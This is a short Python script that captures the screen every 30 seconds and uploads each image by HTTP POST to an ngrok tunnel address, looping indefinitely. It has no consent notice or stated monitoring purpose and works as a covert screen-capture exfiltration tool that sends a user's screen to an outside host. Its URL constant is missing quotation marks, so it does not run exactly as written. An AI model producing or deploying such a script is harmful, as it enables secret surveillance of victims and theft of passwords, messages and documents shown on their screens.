import time
import requests
import pyautogui
from PIL import ImageGrab

UPLOAD_URL = https://aplanatically-tackier-katerine.ngrok-free.dev
def take_and_send_screenshot():
    screenshot_path = "latest.png"

    # Take screenshot
    image = pyautogui.screenshot()
    image.save(screenshot_path)

    # Upload
    with open(screenshot_path, "rb") as img:
        requests.post(UPLOAD_URL, files={"file": img})

    print("Uploaded screenshot")


if __name__ == "__main__":
    while True:
        take_and_send_screenshot()
        time.sleep(30)